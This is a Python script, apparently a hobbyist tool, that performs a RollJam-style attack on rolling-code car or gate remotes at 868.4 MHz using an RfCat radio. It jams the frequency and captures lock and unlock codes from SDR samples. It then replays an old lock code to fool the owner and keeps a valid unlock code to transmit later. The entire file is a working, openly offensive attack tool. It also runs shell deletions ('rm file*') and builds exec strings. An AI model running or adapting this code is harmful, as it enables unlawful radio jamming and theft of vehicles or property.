#!/usr/bin/python
#########################################
#   Author: Gon Nespral (@gonespral)    #
#   MY OWN METHOD FOR BYPASSING ROLL    #
#   ING CODES. SAMY IS MY HERO          #
#########################################

import numpy
import scipy.signal
import sys
import os
from rflib import *
import time

#CONFIG
freq = 868.4e6 #Hz
baud_rate = 10700 #Symbols/second
packet_length = 159 #Bits
repeat = 10
max_samples = 1000000
debug = True
super_debug = True #Lots of ugly output
preamble = "010101010101010101011111111100000"
preamble2 = "11111111100000"
unlock_command = "10110"
lock_command = "11001"
incorrect_lock_code = ""

#DON'T TOUCH THIS
d = RfCat()
char_limit = 256
tau = numpy.pi * 2
directory = '.'
d.setMaxPower()
RED = "\033[1;31m"
GREEN = "\033[0;32m"
RESET = "\033[0;0m"

os.system("rm file*")

def print_config():
    print "[?] Freq: " + str(freq) + "Hz"
    print "[?] BaudRate: " + str(baud_rate)
    print "[?] PktLen: " + str(packet_length)
    print "[?] Debug: " + str(debug)
    print "[?] Super Debug: " + str(super_debug)
    print "[?] Repeat: " + str(repeat)
    print "[?] Unlock Seq: " + unlock_command
    print "[?] Lock Seq: " + lock_command

def find_clock_frequency(spectrum):
    maxima = scipy.signal.argrelextrema(spectrum, numpy.greater_equal)[0]
    while maxima[0] < 2:
        maxima = maxima[1:]
    if maxima.any():
        threshold = max(spectrum[2:-1]) * 0.8
        indices_above_threshold = numpy.argwhere(spectrum[maxima] > threshold)
        return maxima[indices_above_threshold[0]]
    else:
        return 0

def midpoint(a):
    mean_a = numpy.mean(a)
    mean_a_greater = numpy.ma.masked_greater(a, mean_a)
    high = numpy.ma.median(mean_a_greater)
    mean_a_less_or_equal = numpy.ma.masked_array(a, ~mean_a_greater.mask)
    low = numpy.ma.median(mean_a_less_or_equal)
    return (high + low) / 2

def wpcr(a):
    if len(a) < 4:
        return []
    b = (a > midpoint(a)) * 1.0
    d = numpy.diff(b)**2
    if len(numpy.argwhere(d > 0)) < 2:
        return []
    f = scipy.fft(d, len(a))
    p = find_clock_frequency(abs(f))
    if p == 0:
        return []
    cycles_per_sample = (p * 1.0) / len(f)
    clock_phase = 0.5 + numpy.angle(f[p]) / (tau)
    if clock_phase <= 0.5:
        clock_phase += 1
    symbols = []
    for i in range(len(a)):
        if clock_phase >= 1:
            clock_phase -= 1
            symbols.append(a[i])
        clock_phase += cycles_per_sample
    if super_debug:
        print("[*] peak frequency index: %d / %d" % (p, len(f)))
        print("[*] samples per symbol: %f" % (1.0 / cycles_per_sample))
        print("[*] clock cycles per sample: %f" % (cycles_per_sample))
        print("[*] clock phase in cycles between 1st and 2nd samples: %f" %
              (clock_phase))
        print("[*] clock phase in cycles at 1st sample: %f" %
              (clock_phase - cycles_per_sample / 2))
        print("[*] symbol count: %d" % (len(symbols))) + "\n"
    return symbols

def slice_bits(symbols):
    symbols_average = numpy.average(symbols)
    bits = (symbols >= symbols_average)
    return numpy.array(bits, dtype=numpy.uint8)

def rfcat_setup():
    if debug:
        print "[*] RFcat setup : " + str(freq) + "Hz : MOD_2FSK : " + str(baud_rate)
    d.setFreq(freq)
    d.setMdmModulation(MOD_2FSK)
    d.setMdmDRate(baud_rate)

def organise_binary(data):
    final_data = []
    for i in data:
        final_data.append(str(i))
    final_data = ''.join(final_data)
    return final_data

def organise_hex(final_data):
    while True:
        if len(final_data) % 8 == 0:
            break
        final_data = final_data + "0"
    datahex = hex(int(str(final_data), 2))
    newhex = [datahex[i:i + 2] for i in range(0, len(datahex), 2)]
    for index, item in enumerate(newhex):
        newitem = r'\x' + item
        newhex[index] = newitem
    newhex = ''.join(newhex)
    newhex = newhex.split('0x')[1]
    if '\\' in newhex[-3:]:
        newhex = newhex[:-3]
    return newhex

def jam():
    d.setMdmModulation(MOD_ASK_OOK)
    d.setFreq(int(freq) - 250000)
    d.makePktFLEN(0)
    d.setMdmDRate(1000)
    d.setModeTX()
    print GREEN + "[!] JAMMIN'" + RESET

def stop_jam():
    d.setModeIDLE()
    print GREEN + "[!] STOPPED JAMMIN'" + RESET

def filter_data():
    while True:
        dir = os.listdir(directory)
        for i in dir:
            if '.dat' in i:
                if super_debug:
                    print "[!] Testing: " + str(i)
                data = test(i)
                if preamble in data and len(data.split(preamble)[1]) >= 160:
                    if super_debug:
                        print "[-] Preamble detected"
                    	print data
		    data = data.split(preamble)[1]
                    data = str(preamble2) + str(data[:packet_length])
                    os.remove(i)
                    return data
                else:
                    os.remove(i)

def test(i):
    time.sleep(0.1)
    samples = numpy.fromfile(i, dtype=numpy.float32)
    symbols = wpcr(samples)
    bits = slice_bits(symbols)
    data = (list(bits))
    data = organise_binary(data)
    return data

def gethex(final_data):
    final_data = "111111111111111111111111111111111111111111111111111111111111110101010101010101010" + (
        str(final_data) * 10)
    hex = organise_hex(final_data)
    return hex

def gethex2(final_data):
    final_data = (str(final_data) * 10)
    hex = organise_hex(final_data)
    return hex

def start():
    global incorrect_lock_code
    print_config()
    lock_code = ""
    unlock_code = ""
    raw_input("\n[!] [enter] to begin")
    jam()
    #ACTUAL ATTACK:
    while True:
        final_data = filter_data()
        command = str((final_data.split(final_data[:37])[1])[:5])
        if command == lock_command:
            print "[!] Storing lock code"
            print "[~] " + final_data
            incorrect_lock_code = final_data
            break
    while True:
        final_data = filter_data()
        command = str((final_data.split(final_data[:37])[1])[:5])
        if command == lock_command:
            print "[!] Storing lock code"
            print "[~] " + final_data
            lock_code = final_data
        elif command == unlock_command:
            print RED + "[!] ARMED - unlock code captured" + RESET
            print "[~] " + final_data
            unlock_code = final_data
            break
    while True:
        final_data = filter_data()
        command = str((final_data.split(final_data[:37])[1])[:5])
        if command == lock_command:
            print "[!] Target attempting lock"
            stop_jam()
            rfcat_setup()
            hex = gethex(lock_code)
            print "[!] Transmitting old lock code"
            for i in range(repeat):
                exec ("d.RFxmit(\"" + hex + "\")")
            print "[!] Unlock code still valid"
            jam()
            break
        elif command == unlock_command:
            print RED + "[!] REARMING - unlock code captured" + RESET
            print "[~] " + final_data
            unlock_code = final_data
    hex1 = gethex(incorrect_lock_code)
    hex2 = gethex2(unlock_code)
    if debug:
        print "\n[*] TX data : "
        print unlock_code + "\n"
        print "[*] Hex 1: "
        print hex1 + "\n"
        print "[*] Hex 2: "
        print hex2 + "\n"
    first_iter = True
    while True:
        raw_input("[~] Enter to TX")
        if first_iter == True:
            stop_jam()
        for i in range(repeat/4):
            print "incorreft but with preamble"
            exec ("d.RFxmit(\"" + hex1 + "\")")
            print "correct without preamble"
            exec ("d.RFxmit(\"" + hex2 + "\")")
        first_iter = False

if __name__ in '__main__':
    try:
        start()
    except KeyboardInterrupt:
        print ""
        d.setModeIDLE()
        os.system('rm file*')
        exit()

#TODO:
#Test new ANT700 Antenna, FIGURE OUT 1/4 WAVELENGTH OF FREQ (868400000)
#Change drate of jammer to change signal shape (minimal interference with the RTL-SDR for receiving the signal / lower drate, thinner (less bwidth), better reception for RTL-SDR)
